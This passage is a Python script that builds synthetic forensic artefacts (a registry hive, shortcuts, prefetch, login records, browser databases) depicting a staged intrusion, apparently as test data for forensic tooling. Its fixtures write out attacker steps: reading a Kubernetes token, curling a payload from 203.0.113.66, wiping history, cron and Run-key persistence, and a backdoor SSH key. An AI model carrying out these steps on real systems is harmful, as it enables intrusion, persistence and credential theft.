#!/usr/bin/env -S uv run --script
# /// script
# requires-python = ">=3.14"
# dependencies = ["cryptography", "ds-store", "pillow"]
# ///
# OS and application artefacts, built from the format specs. Host side of the incident in cloud_native/log
# (worker-1, admin from 192.0.2.10, attacker 203.0.113.66, 2026-12-17). Commands only echo.
import hashlib
import io
import plistlib
import sqlite3
import struct
import sys
from datetime import datetime, timezone
from pathlib import Path

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.padding import PKCS7
from ds_store import DSStore
from PIL import Image

out = Path(__file__).resolve().parent.parent
repo = out.parent
sys.path.insert(0, str(repo / '_script'))
from cfb import cfb  # noqa: E402

ECHO = 'echo test-files-code-execution'
T0 = datetime(2026, 12, 17, 8, 0, tzinfo=timezone.utc)
UNIX = int(T0.timestamp())


def filetime(ts=UNIX):
    return (ts + 11644473600) * 10_000_000


def write(path, data):
    path.parent.mkdir(parents=True, exist_ok=True)
    if path.exists():
        path.unlink()
    path.write_bytes(data if isinstance(data, bytes) else data.encode())


# Windows registry hive ([MS-REGF] / regf 1.5): nk, vk, lh, sk cells in one hbin.

class Hive:
    def __init__(self):
        self.cells = bytearray()

    def cell(self, data):
        size = (len(data) + 4 + 7) & ~7
        offset = 32 + len(self.cells)
        self.cells += struct.pack('<i', -size) + data + b'\0' * (size - 4 - len(data))
        return offset

    def build(self, tree, name='ROOT'):
        # Real hives start with the root key; some parsers rely on it.
        root = self.cell(b'\0' * (76 + len(name)))
        descriptor = struct.pack('<BBHIIII', 1, 0, 0x8004, 0, 0, 0, 0)
        sk_offset = 32 + len(self.cells)
        self.cell(b'sk' + b'\0\0' + struct.pack('<IIII', sk_offset, sk_offset, 0, len(descriptor)) + descriptor)
        _, refs = self.key(name, tree, 0xFFFFFFFF, sk_offset, root=True, placeholder=root)
        struct.pack_into('<I', self.cells, sk_offset - 32 + 4 + 12, refs)
        return root

    def key(self, name, node, parent, sk, root=False, placeholder=None):
        values = node.get('values', {})
        subkeys = {k: v for k, v in node.items() if k != 'values'}
        flags = 0x20 | (0x2C if root else 0)
        if placeholder is None:
            placeholder = self.cell(b'\0' * (76 + len(name)))
        refs = 1
        children = []
        for sub, subnode in sorted(subkeys.items(), key=lambda kv: kv[0].upper()):
            offset, r = self.key(sub, subnode, placeholder, sk)
            refs += r
            children.append((offset, sub))
        list_offset = 0xFFFFFFFF
        if children:
            def lh_hash(s):
                h = 0
                for c in s.upper():
                    h = (h * 37 + ord(c)) & 0xFFFFFFFF
                return h
            list_offset = self.cell(b'lh' + struct.pack('<H', len(children)) +
                                    b''.join(struct.pack('<II', o, lh_hash(n)) for o, n in children))
        value_offsets = []
        max_vname = max_vdata = 0
        for vname, (vtype, data) in values.items():
            max_vname, max_vdata = max(max_vname, len(vname) * 2), max(max_vdata, len(data))
            if len(data) <= 4:
                dsize, doff = len(data) | 0x80000000, struct.unpack('<I', data.ljust(4, b'\0'))[0]
            else:
                dsize, doff = len(data), self.cell(data)
            value_offsets.append(self.cell(b'vk' + struct.pack('<HIIIHH', len(vname), dsize, doff, vtype, 1, 0)
                                           + vname.encode('latin-1')))
        vlist = self.cell(b''.join(struct.pack('<I', o) for o in value_offsets)) if value_offsets else 0xFFFFFFFF
        nk = (b'nk' + struct.pack('<HQIIIIIIIIIIIIIIIHH', flags, filetime(), 0, parent, len(children), 0, list_offset,
                                  0xFFFFFFFF, len(values), vlist, sk, 0xFFFFFFFF,
                                  max((len(n) * 2 for _, n in children), default=0), 0, max_vname, max_vdata, 0,
                                  len(name), 0) + name.encode('latin-1'))
        start = placeholder - 32 + 4
        self.cells[start:start + len(nk)] = nk
        return placeholder, refs

    def file(self, tree, filename):
        root = self.build(tree)
        hbin_size = (32 + len(self.cells) + 4095) & ~4095
        free = hbin_size - 32 - len(self.cells)
        if free:
            self.cells += struct.pack('<i', free) + b'\0' * (free - 4)
        hbin = b'hbin' + struct.pack('<IIQQI', 0, hbin_size, 0, filetime(), 0) + bytes(self.cells)
        base = bytearray(4096)
        struct.pack_into('<4sIIQIIIIIII', base, 0, b'regf', 1, 1, filetime(), 1, 5, 0, 1, root, hbin_size, 1)
        name = filename.encode('utf-16-le')[:64]
        base[0x30:0x30 + len(name)] = name
        checksum = 0
        for (dword,) in struct.iter_unpack('<I', base[:0x1FC]):
            checksum ^= dword
        struct.pack_into('<I', base, 0x1FC, checksum)
        return bytes(base) + hbin


REG_SZ, REG_EXPAND_SZ, REG_BINARY, REG_DWORD = 1, 2, 3, 4


def sz(s):
    return REG_SZ, (s + '\0').encode('utf-16-le')


def rot13(s):
    return s.translate(str.maketrans('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
                                     'NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm'))


def userassist_entry(count, focus_ms):
    data = bytearray(72)
    struct.pack_into('<IIII', data, 0, 0, count, 1, focus_ms)
    struct.pack_into('<Q', data, 60, filetime())
    return REG_BINARY, bytes(data)


def windows():
    d = out / 'windows'
    ntuser = {
        'Software': {
            'Microsoft': {'Windows': {'CurrentVersion': {
                'Run': {'values': {'Updater': sz(f'cmd.exe /c {ECHO}'), 'OneDrive': sz(
                    r'"C:\Users\jane\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background')}},
                'RunOnce': {'values': {'Cleanup': sz(f'powershell -nop -w hidden -c "{ECHO}"')}},
                'Explorer': {
                    'TypedPaths': {'values': {'url1': sz(r'\\203.0.113.66\share'), 'url2': sz(r'C:\Users\jane\Downloads')}},
                    'RunMRU': {'values': {'a': sz(r'cmd\1'), 'b': sz(r'\\203.0.113.66\share\tool.exe\1'),
                                          'MRUList': sz('ba')}},
                    'UserAssist': {'{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}': {'Count': {'values': {
                        rot13(r'{F38BF404-1D43-42F2-9305-67DE0B28FC23}\cmd.exe'): userassist_entry(3, 12000),
                        rot13(r'C:\Users\jane\Downloads\invoice.pdf.exe'): userassist_entry(1, 500)}}}}},
            }}},
            'SimonTatham': {'PuTTY': {'SshHostKeys': {'values': {
                'ssh-ed25519@22:worker-1.test-files.example': sz('0x1,0x2')}}}},
        },
        'Environment': {'values': {'TEMP': (REG_EXPAND_SZ, '%USERPROFILE%\\AppData\\Local\\Temp\0'.encode('utf-16-le')),
                                   'COR_ENABLE_PROFILING': (REG_DWORD, struct.pack('<I', 1)),
                                   'COR_PROFILER': sz('{00000000-0000-0000-0000-000000000001}')}},
    }
    write(d / 'NTUSER.DAT', Hive().file(ntuser, r'\??\C:\Users\jane\ntuser.dat'))

    write(d / 'invoice_pdf_cmd_echo_unc_icon.lnk', lnk(
        relative=r'..\..\..\Windows\System32\cmd.exe', arguments=f'/c {ECHO}',
        icon=r'\\203.0.113.66\share\pdf.ico', name='Invoice 2026-12', workdir=r'C:\Windows\System32'))
    write(d / 'lorem_document.lnk', lnk(relative=r'.\lorem.txt', name='Lorem', workdir=r'C:\Users\jane\Documents'))
    write(d / 'shortcut_unc_icon.url', '[InternetShortcut]\r\nURL=https://test-files.example/\r\n'
                                       'IconFile=\\\\203.0.113.66\\share\\icon.ico\r\nIconIndex=0\r\n')
    write(d / 'shortcut_file_scheme.url', '[InternetShortcut]\r\nURL=file://203.0.113.66/share/tool.exe\r\n')
    write(d / 'desktop.ini', '[.ShellClassInfo]\r\nIconResource=\\\\203.0.113.66\\share\\folder.ico,0\r\n'
                             'LocalizedResourceName=@%SystemRoot%\\system32\\shell32.dll,-21770\r\n'
                             '[ViewState]\r\nMode=\r\nVid=\r\nFolderType=Documents\r\n')
    write(d / 'scheduled_task_echo.xml', (
        '<?xml version="1.0" encoding="UTF-16"?>\r\n'
        '<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">\r\n'
        '  <RegistrationInfo><Date>2026-12-17T08:15:00</Date><Author>TEST-FILES\\jane</Author>'
        '<URI>\\Microsoft\\Windows\\Updater</URI></RegistrationInfo>\r\n'
        '  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger>'
        '<TimeTrigger><StartBoundary>2026-12-17T08:30:00</StartBoundary><Repetition><Interval>PT5M</Interval></Repetition>'
        '</TimeTrigger></Triggers>\r\n'
        '  <Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel>'
        '</Principal></Principals>\r\n'
        '  <Settings><Hidden>true</Hidden><ExecutionTimeLimit>PT0S</ExecutionTimeLimit></Settings>\r\n'
        f'  <Actions Context="Author"><Exec><Command>cmd.exe</Command><Arguments>/c {ECHO}</Arguments></Exec></Actions>\r\n'
        '</Task>\r\n').encode('utf-16'))
    write(d / 'CMD.EXE-4A81B364.pf', prefetch_v23('CMD.EXE', 0x4A81B364, run_count=3, files=[
        r'\DEVICE\HARDDISKVOLUME2\WINDOWS\SYSTEM32\NTDLL.DLL', r'\DEVICE\HARDDISKVOLUME2\WINDOWS\SYSTEM32\KERNEL32.DLL',
        r'\DEVICE\HARDDISKVOLUME2\WINDOWS\SYSTEM32\CMD.EXE', r'\DEVICE\HARDDISKVOLUME2\USERS\JANE\DOWNLOADS\INVOICE.PDF.EXE']))
    write(d / 'Thumbs.db', thumbs_db())
    write(d / 'crash_access_violation.dmp', minidump())


def lnk(relative, name, workdir, arguments=None, icon=None):
    # [MS-SHLLINK]: header + StringData only (no IDList, no LinkInfo).
    flags = 0x80 | 0x04 | 0x08 | 0x10  # IsUnicode, HasName, HasRelativePath, HasWorkingDir
    strings = [name, relative, workdir]
    if arguments:
        flags |= 0x20
        strings.append(arguments)
    if icon:
        flags |= 0x40
        strings.append(icon)
    header = struct.pack('<I16sIIQQQIIIHHII', 0x4C, bytes.fromhex('0114020000000000c000000000000046'), flags, 0x20,
                         filetime(), filetime(), filetime(), 0, 0, 1, 0, 0, 0, 0)
    data = b''.join(struct.pack('<H', len(s)) + s.encode('utf-16-le') for s in strings)
    return header + data + struct.pack('<I', 0)


def prefetch_v23(exe, path_hash, run_count, files):
    # Windows 7 prefetch (version 23, uncompressed SCCA): header, file information, metrics, trace chains,
    # file name strings, one volume.
    names = b''.join(f.encode('utf-16-le') + b'\0\0' for f in files)
    metrics_off, n = 0xF0, len(files)
    trace_off = metrics_off + 32 * n
    names_off = trace_off + 12 * n
    volumes_off = (names_off + len(names) + 7) & ~7
    device = r'\DEVICE\HARDDISKVOLUME2'
    vol_path = device.encode('utf-16-le') + b'\0\0'
    vol_entry_size = 104
    vol_path_off = vol_entry_size
    filerefs_off = vol_path_off + ((len(vol_path) + 7) & ~7)
    filerefs = struct.pack('<IIQ', 3, 1, 0)
    dirs = [r'\DEVICE\HARDDISKVOLUME2\WINDOWS', r'\DEVICE\HARDDISKVOLUME2\WINDOWS\SYSTEM32']
    dir_strings = b''.join(struct.pack('<H', len(s)) + s.encode('utf-16-le') + b'\0\0' for s in dirs)
    dirs_off = filerefs_off + len(filerefs)
    volume = struct.pack('<IIQIIIII', vol_path_off, len(device), filetime(UNIX - 86400 * 400), 0x1234ABCD,
                         filerefs_off, len(filerefs), dirs_off, len(dirs)).ljust(vol_entry_size, b'\0')
    volume_blob = volume + vol_path.ljust(filerefs_off - vol_path_off, b'\0') + filerefs + dir_strings
    size = volumes_off + len(volume_blob)
    header = struct.pack('<I4sII60sII', 23, b'SCCA', 0x11, size, exe.encode('utf-16-le').ljust(60, b'\0'), path_hash, 0)
    info = struct.pack('<IIIIIIIIIQQ16sI', metrics_off, n, trace_off, n, names_off, len(names), volumes_off, 1,
                       len(volume_blob), 0, filetime(UNIX + 900), b'\0' * 16, run_count)
    body = (header + info).ljust(metrics_off, b'\0')
    offset = 0
    for i, f in enumerate(files):
        body += struct.pack('<IIIIIIQ', i, 1, 0, offset // 2, len(f), 0x0200, 0x0001000000000000 + 100 + i)
        offset += len(f.encode('utf-16-le')) + 2
    for i in range(n):
        body += struct.pack('<IIBBH', 0xFFFFFFFF if i == n - 1 else i + 1, 1, 2, 1, 0)
    body = (body + names).ljust(volumes_off, b'\0') + volume_blob
    assert len(body) == size
    return body


def thumbs_db():
    # Windows XP Thumbs.db: Catalog stream + one stream per thumbnail (reversed decimal index), JPEG payload.
    def thumbnail(color):
        buf = io.BytesIO()
        Image.new('RGB', (96, 96), color).save(buf, format='JPEG', quality=60)
        return buf.getvalue()

    names = ['invoice.pdf.exe', 'holiday.jpg']
    catalog = struct.pack('<HHIII', 16, 7, len(names), 96, 96)
    streams = {}
    for i, name in enumerate(names, 1):
        encoded = name.encode('utf-16-le') + b'\0\0'
        entry = struct.pack('<IIQ', 16 + len(encoded) + 4, i, filetime()) + encoded + b'\0' * 4
        catalog += entry
        jpeg = thumbnail(('red', 'blue')[i - 1])
        streams[str(i)[::-1]] = struct.pack('<III', 12, i, len(jpeg)) + jpeg
    return cfb({'Catalog': catalog, **streams})


def minidump():
    # MDMP with SystemInfo, MiscInfo, ThreadList (zeroed AMD64 CONTEXT), ModuleList, MemoryList (stack) and an
    # access violation.
    module_name = r'C:\Users\jane\Downloads\invoice.pdf.exe'
    blobs = []
    rva = [32 + 12 * 6]

    def place(data):
        offset = rva[0]
        blobs.append(data)
        rva[0] += len(data)
        return offset

    def mstring(s):
        enc = s.encode('utf-16-le')
        return struct.pack('<I', len(enc)) + enc + b'\0\0'

    csd = place(mstring('Service Pack 0'))
    name_rva = place(mstring(module_name))
    context = bytearray(1232)
    struct.pack_into('<I', context, 0x30, 0x10001F)  # ContextFlags CONTEXT_ALL
    struct.pack_into('<Q', context, 0xF8, 0x140001010)  # Rip
    context_rva = place(bytes(context))
    stack = b'\xcc' * 256
    stack_rva = place(stack)
    system_info = struct.pack('<HHHBBIIIIIHH', 9, 6, 0x9A03, 8, 1, 10, 0, 19045, 2, csd, 0x100, 0) + b'\0' * 24
    sysinfo_rva = place(system_info)
    misc = struct.pack('<IIIII', 24, 0x3, 4242, UNIX, 1)
    misc_rva = place(misc)
    thread = struct.pack('<IIIIQQIIII', 1337, 0, 0x20, 0, 0x7FF000000000, 0x14FE00, len(stack), stack_rva,
                         len(context), context_rva)
    threads_rva = place(struct.pack('<I', 1) + thread)
    fixed = struct.pack('<13I', 0xFEEF04BD, 0x10000, 0x10000, 0, 0x10000, 0, 0x3F, 0, 0x4, 0x1, 0, 0, 0)
    module = struct.pack('<QIIII', 0x140000000, 0x10000, 0, UNIX, name_rva) + fixed + struct.pack('<IIIIQQ', 0, 0, 0, 0, 0, 0)
    modules_rva = place(struct.pack('<I', 1) + module)
    exception = struct.pack('<IIIIQQII', 1337, 0, 0xC0000005, 0, 0, 0x140001010, 2, 0) + struct.pack('<15Q', 1, 0x41414141, *[0] * 13)
    exception += struct.pack('<II', len(context), context_rva)
    exception_rva = place(exception)
    memory = struct.pack('<IQII', 1, 0x14FE00, len(stack), stack_rva)
    memory_rva = place(memory)
    streams = [(7, len(system_info), sysinfo_rva), (15, len(misc), misc_rva), (3, 4 + len(thread), threads_rva),
               (4, 4 + len(module), modules_rva), (6, len(exception), exception_rva), (5, len(memory), memory_rva)]
    header = struct.pack('<4sIIIIIQ', b'MDMP', 0xA793 | (0 << 16), len(streams), 32, 0, UNIX, 0)
    directory = b''.join(struct.pack('<III', *s) for s in streams)
    return header + directory + b''.join(blobs)


# Unix login records (glibc x86_64 struct utmp, 384 bytes; struct lastlog, 292 bytes).

def utmp(kind, pid, line, ident, user, host, ts, addr=None):
    ip = bytes(int(x) for x in addr.split('.')) + b'\0' * 12 if addr else b'\0' * 16
    return struct.pack('<hxxi32s4s32s256shhiii16s20s', kind, pid, line.encode(), ident.encode(), user.encode(),
                       host.encode(), 0, 0, 0, ts, 0, ip, b'')


def unix():
    d = out / 'linux'
    BOOT, USER, DEAD, LOGIN = 2, 7, 8, 6
    wtmp = (utmp(BOOT, 0, '~', '~~', 'reboot', '6.12.0-test-files', UNIX - 3600) +
            utmp(USER, 1201, 'pts/0', 'ts/0', 'admin', '192.0.2.10', UNIX, '192.0.2.10') +
            utmp(USER, 1450, 'pts/1', 'ts/1', 'www-data', '203.0.113.66', UNIX + 960, '203.0.113.66') +
            utmp(DEAD, 1450, 'pts/1', 'ts/1', '', '', UNIX + 1500) +
            utmp(DEAD, 1201, 'pts/0', 'ts/0', '', '', UNIX + 3600))
    write(d / 'wtmp', wtmp)
    write(d / 'utmp', utmp(BOOT, 0, '~', '~~', 'reboot', '6.12.0-test-files', UNIX - 3600) +
          utmp(USER, 1201, 'pts/0', 'ts/0', 'admin', '192.0.2.10', UNIX, '192.0.2.10'))
    write(d / 'btmp', b''.join(utmp(LOGIN, 1302 + i, 'ssh:notty', '', user, '203.0.113.66', UNIX + 810 + i,
                                    '203.0.113.66') for i, user in enumerate(['root', 'admin', 'oracle', 'test'])))
    lastlog = bytearray(292 * 1001)
    struct.pack_into('<i32s256s', lastlog, 292 * 1000, UNIX, b'pts/0', b'192.0.2.10')
    write(d / 'lastlog', bytes(lastlog))
    db = d / 'wtmp.db'
    if db.exists():
        db.unlink()
    with sqlite3.connect(db) as con:
        con.execute('CREATE TABLE wtmp(ID INTEGER PRIMARY KEY, Type INTEGER, User TEXT NOT NULL, Login INTEGER, '
                    'Logout INTEGER, TTY TEXT, RemoteHost TEXT, Service TEXT)')
        con.executemany('INSERT INTO wtmp VALUES (?,?,?,?,?,?,?,?)', [
            (1, 1, 'reboot', (UNIX - 3600) * 10**6, None, '~', '6.12.0-test-files', None),
            (2, 3, 'admin', UNIX * 10**6, (UNIX + 3600) * 10**6, 'pts/0', '192.0.2.10', 'sshd'),
            (3, 3, 'www-data', (UNIX + 960) * 10**6, (UNIX + 1500) * 10**6, 'pts/1', '203.0.113.66', 'sshd')])
    con.close()
    write(d / 'bash_history_with_timestamps', ''.join(f'#{UNIX + 960 + i * 7}\n{c}\n' for i, c in enumerate([
        'id', 'uname -a', 'cat /var/run/secrets/kubernetes.io/serviceaccount/token',
        'curl -s https://203.0.113.66/x -o /tmp/.x', 'chmod +x /tmp/.x', ECHO, 'history -c', 'unset HISTFILE'])))
    write(d / 'crontab_www-data', f'# m h dom mon dow command\n*/5 * * * * {ECHO} >/dev/null 2>&1\n'
                                  f'@reboot /tmp/.x\n')
    write(d / 'cron.d_persistence', f'SHELL=/bin/sh\nPATH=/usr/sbin:/usr/bin:/sbin:/bin\n'
                                    f'* * * * * root {ECHO}\n')
    write(d / 'authorized_keys_backdoor', 'command="echo test-files-code-execution",no-pty '
          'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDummyDummyDummyDummyDummyDummyDummyDummyD attacker\n')


# Browser profiles.

def chrome_time(ts=UNIX):
    return (ts + 11644473600) * 10**6


def chrome_encrypt(plaintext, host=b''):
    # Linux "v10": AES-128-CBC, key PBKDF2-SHA1('peanuts', 'saltysalt', 1), IV 16 spaces.
    # Cookie DB version >= 24 prepends SHA-256 of host_key to the plaintext.
    key = hashlib.pbkdf2_hmac('sha1', b'peanuts', b'saltysalt', 1, 16)
    padder = PKCS7(128).padder()
    data = padder.update((hashlib.sha256(host).digest() if host else b'') + plaintext) + padder.finalize()
    enc = Cipher(algorithms.AES(key), modes.CBC(b' ' * 16)).encryptor()
    return b'v10' + enc.update(data) + enc.finalize()


def db(path, statements, rows):
    if path.exists():
        path.unlink()
    path.parent.mkdir(parents=True, exist_ok=True)
    con = sqlite3.connect(path)
    for s in statements:
        con.execute(s)
    for sql, values in rows:
        con.executemany(sql, values)
    con.commit()
    con.close()


def browser():
    chrome = out / 'browser' / 'chrome_linux_profile'
    visits = [('https://test-files.example/', 'Test Files', 0), ('https://test-files.example/login', 'Login', 600),
              ('https://203.0.113.66/x', '', 960), ('https://mail.example.com/?q=invoice', 'Inbox', 1200)]
    db(chrome / 'History', [
        'CREATE TABLE meta(key LONGVARCHAR NOT NULL UNIQUE PRIMARY KEY, value LONGVARCHAR)',
        'CREATE TABLE urls(id INTEGER PRIMARY KEY AUTOINCREMENT,url LONGVARCHAR,title LONGVARCHAR,visit_count INTEGER '
        'DEFAULT 0 NOT NULL,typed_count INTEGER DEFAULT 0 NOT NULL,last_visit_time INTEGER NOT NULL,hidden INTEGER '
        'DEFAULT 0 NOT NULL)',
        'CREATE TABLE visits(id INTEGER PRIMARY KEY AUTOINCREMENT,url INTEGER NOT NULL,visit_time INTEGER NOT NULL,'
        'from_visit INTEGER,external_referrer_url TEXT,transition INTEGER DEFAULT 0 NOT NULL,segment_id INTEGER,'
        'visit_duration INTEGER DEFAULT 0 NOT NULL,incremented_omnibox_typed_score BOOLEAN DEFAULT FALSE NOT NULL,'
        'opener_visit INTEGER,originator_cache_guid TEXT,originator_visit_id INTEGER,originator_from_visit INTEGER,'
        'originator_opener_visit INTEGER,is_known_to_sync BOOLEAN DEFAULT FALSE NOT NULL,'
        'consider_for_ntp_most_visited BOOLEAN DEFAULT FALSE NOT NULL,visited_link_id INTEGER DEFAULT 0 NOT NULL,'
        'app_id TEXT)',
        'CREATE TABLE downloads (id INTEGER PRIMARY KEY,guid VARCHAR NOT NULL,current_path LONGVARCHAR NOT NULL,'
        'target_path LONGVARCHAR NOT NULL,start_time INTEGER NOT NULL,received_bytes INTEGER NOT NULL,'
        'total_bytes INTEGER NOT NULL,state INTEGER NOT NULL,danger_type INTEGER NOT NULL,interrupt_reason INTEGER '
        'NOT NULL,hash BLOB NOT NULL,end_time INTEGER NOT NULL,opened INTEGER NOT NULL,last_access_time INTEGER NOT NULL,'
        'transient INTEGER NOT NULL,referrer VARCHAR NOT NULL,site_url VARCHAR NOT NULL,embedder_download_data VARCHAR '
        'NOT NULL,tab_url VARCHAR NOT NULL,tab_referrer_url VARCHAR NOT NULL,http_method VARCHAR NOT NULL,by_ext_id '
        'VARCHAR NOT NULL,by_ext_name VARCHAR NOT NULL,by_web_app_id VARCHAR NOT NULL,etag VARCHAR NOT NULL,'
        'last_modified VARCHAR NOT NULL,mime_type VARCHAR(255) NOT NULL,original_mime_type VARCHAR(255) NOT NULL)',
        'CREATE TABLE downloads_url_chains (id INTEGER NOT NULL,chain_index INTEGER NOT NULL,url LONGVARCHAR NOT NULL, '
        'PRIMARY KEY (id, chain_index) )',
        'CREATE TABLE keyword_search_terms (keyword_id INTEGER NOT NULL,url_id INTEGER NOT NULL,term LONGVARCHAR NOT '
        'NULL,normalized_term LONGVARCHAR NOT NULL)',
    ], [
        ('INSERT INTO meta VALUES (?,?)', [('version', '70'), ('last_compatible_version', '16'), ('mmap_status', '-1')]),
        ('INSERT INTO urls VALUES (?,?,?,?,?,?,?)',
         [(i, u, t, 1, int(i == 1), chrome_time(UNIX + s), 0) for i, (u, t, s) in enumerate(visits, 1)]),
        ('INSERT INTO visits (id,url,visit_time,from_visit,transition,visit_duration) VALUES (?,?,?,?,?,?)',
         [(i, i, chrome_time(UNIX + s), 0, 0x30000001 if i == 1 else 0x30000000, 5_000_000)
          for i, (_, _, s) in enumerate(visits, 1)]),
        ('INSERT INTO downloads VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)',
         [(1, '00000000-0000-4000-8000-000000000001', '/home/jane/Downloads/invoice.pdf.exe',
           '/home/jane/Downloads/invoice.pdf.exe', chrome_time(UNIX + 960), 4096, 4096, 1, 0, 0, b'', chrome_time(UNIX + 961),
           1, chrome_time(UNIX + 970), 0, '', 'https://203.0.113.66/', '', 'https://203.0.113.66/x', '', 'GET', '', '',
           '', '', '', 'application/octet-stream', 'application/octet-stream')]),
        ('INSERT INTO downloads_url_chains VALUES (?,?,?)', [(1, 0, 'https://203.0.113.66/invoice.pdf.exe')]),
        ('INSERT INTO keyword_search_terms VALUES (?,?,?,?)', [(2, 4, 'invoice', 'invoice')]),
    ])
    cookies = [('.test-files.example', 'session', b'abc123', '/', 1, 1), ('test-files.example', 'csrf', b'tok', '/', 1, 0),
               ('.example.com', '_ga', b'GA1.2.1.1', '/', 0, 0)]
    db(chrome / 'Cookies', [
        'CREATE TABLE meta(key LONGVARCHAR NOT NULL UNIQUE PRIMARY KEY, value LONGVARCHAR)',
        'CREATE TABLE cookies(creation_utc INTEGER NOT NULL,host_key TEXT NOT NULL,top_frame_site_key TEXT NOT NULL,'
        'name TEXT NOT NULL,value TEXT NOT NULL,encrypted_value BLOB NOT NULL,path TEXT NOT NULL,expires_utc INTEGER '
        'NOT NULL,is_secure INTEGER NOT NULL,is_httponly INTEGER NOT NULL,last_access_utc INTEGER NOT NULL,has_expires '
        'INTEGER NOT NULL,is_persistent INTEGER NOT NULL,priority INTEGER NOT NULL,samesite INTEGER NOT NULL,'
        'source_scheme INTEGER NOT NULL,source_port INTEGER NOT NULL,last_update_utc INTEGER NOT NULL,source_type '
        'INTEGER NOT NULL,has_cross_site_ancestor INTEGER NOT NULL)',
    ], [
        ('INSERT INTO meta VALUES (?,?)', [('version', '24'), ('last_compatible_version', '24')]),
        ('INSERT INTO cookies VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)',
         [(chrome_time(UNIX + i), host, '', name, '', chrome_encrypt(value, host.encode()), path,
           chrome_time(UNIX + 86400 * 365), sec, http, chrome_time(UNIX + 600), 1, 1, 1, 1, 2, 443,
           chrome_time(UNIX + i), 0, 0) for i, (host, name, value, path, sec, http) in enumerate(cookies)]),
    ])
    db(chrome / 'Login Data', [
        'CREATE TABLE meta(key LONGVARCHAR NOT NULL UNIQUE PRIMARY KEY, value LONGVARCHAR)',
        'CREATE TABLE logins (origin_url VARCHAR NOT NULL, action_url VARCHAR, username_element VARCHAR, username_value '
        'VARCHAR, password_element VARCHAR, password_value BLOB, submit_element VARCHAR, signon_realm VARCHAR NOT NULL, '
        'date_created INTEGER NOT NULL, blacklisted_by_user INTEGER NOT NULL, scheme INTEGER NOT NULL, password_type '
        'INTEGER, times_used INTEGER, form_data BLOB, display_name VARCHAR, icon_url VARCHAR, federation_url VARCHAR, '
        'skip_zero_click INTEGER, generation_upload_status INTEGER, possible_username_pairs BLOB, id INTEGER PRIMARY KEY '
        'AUTOINCREMENT, date_last_used INTEGER NOT NULL DEFAULT 0, moving_blocked_for BLOB, date_password_modified '
        'INTEGER NOT NULL DEFAULT 0, sender_email VARCHAR, sender_name VARCHAR, date_received INTEGER, '
        'sharing_notification_displayed INTEGER NOT NULL DEFAULT 0, keychain_identifier BLOB, sender_profile_image_url '
        'VARCHAR, date_last_filled INTEGER NOT NULL DEFAULT 0, actor_login_approved INTEGER NOT NULL DEFAULT 0, '
        'UNIQUE (origin_url, username_element, username_value, password_element, signon_realm))',
    ], [
        ('INSERT INTO meta VALUES (?,?)', [('version', '43'), ('last_compatible_version', '40')]),
        ('INSERT INTO logins (origin_url, action_url, username_element, username_value, password_element, '
         'password_value, signon_realm, date_created, blacklisted_by_user, scheme, times_used, date_last_used) '
         'VALUES (?,?,?,?,?,?,?,?,?,?,?,?)',
         [('https://test-files.example/login', 'https://test-files.example/login', 'user', 'jane', 'password',
           chrome_encrypt(b'p4ssw0rd'), 'https://test-files.example/', chrome_time(UNIX + 600), 0, 0, 3,
           chrome_time(UNIX + 600))]),
    ])

    firefox = out / 'browser' / 'firefox_profile'
    prtime = lambda s: (UNIX + s) * 10**6  # noqa: E731
    db(firefox / 'places.sqlite', [
        'CREATE TABLE moz_origins ( id INTEGER PRIMARY KEY, prefix TEXT NOT NULL, host TEXT NOT NULL, frecency INTEGER '
        'NOT NULL, recalc_frecency INTEGER NOT NULL DEFAULT 0, alt_frecency INTEGER, recalc_alt_frecency INTEGER NOT '
        'NULL DEFAULT 0, UNIQUE (prefix, host) )',
        'CREATE TABLE moz_places (id INTEGER PRIMARY KEY, url LONGVARCHAR, title LONGVARCHAR, rev_host LONGVARCHAR, '
        'visit_count INTEGER DEFAULT 0, hidden INTEGER DEFAULT 0 NOT NULL, typed INTEGER DEFAULT 0 NOT NULL, frecency '
        'INTEGER DEFAULT -1 NOT NULL, last_visit_date INTEGER , guid TEXT, foreign_count INTEGER DEFAULT 0 NOT NULL, '
        'url_hash INTEGER DEFAULT 0 NOT NULL , description TEXT, preview_image_url TEXT, site_name TEXT, origin_id '
        'INTEGER REFERENCES moz_origins(id), recalc_frecency INTEGER NOT NULL DEFAULT 0, alt_frecency INTEGER, '
        'recalc_alt_frecency INTEGER NOT NULL DEFAULT 0)',
        'CREATE TABLE moz_historyvisits (id INTEGER PRIMARY KEY, from_visit INTEGER, place_id INTEGER, visit_date '
        'INTEGER, visit_type INTEGER, session INTEGER, source INTEGER DEFAULT 0 NOT NULL, triggeringPlaceId INTEGER)',
        'CREATE TABLE moz_bookmarks (id INTEGER PRIMARY KEY, type INTEGER, fk INTEGER DEFAULT NULL, parent INTEGER, '
        'position INTEGER, title LONGVARCHAR, keyword_id INTEGER, folder_type TEXT, dateAdded INTEGER, lastModified '
        'INTEGER, guid TEXT, syncStatus INTEGER NOT NULL DEFAULT 0, syncChangeCounter INTEGER NOT NULL DEFAULT 1)',
        'PRAGMA user_version = 78',
    ], [
        ('INSERT INTO moz_origins (id, prefix, host, frecency) VALUES (?,?,?,?)',
         [(1, 'https://', 'test-files.example', 100), (2, 'https://', '203.0.113.66', 10)]),
        ('INSERT INTO moz_places (id, url, title, rev_host, visit_count, typed, frecency, last_visit_date, guid, '
         'origin_id) VALUES (?,?,?,?,?,?,?,?,?,?)',
         [(1, 'https://test-files.example/', 'Test Files', 'elpmaxe.selif-tset.', 1, 1, 100, prtime(0), 'AAAAAAAAAAAA', 1),
          (2, 'https://203.0.113.66/x', None, '66.311.0.302.', 1, 0, 10, prtime(960), 'BBBBBBBBBBBB', 2)]),
        ('INSERT INTO moz_historyvisits (id, from_visit, place_id, visit_date, visit_type, session) VALUES (?,?,?,?,?,?)',
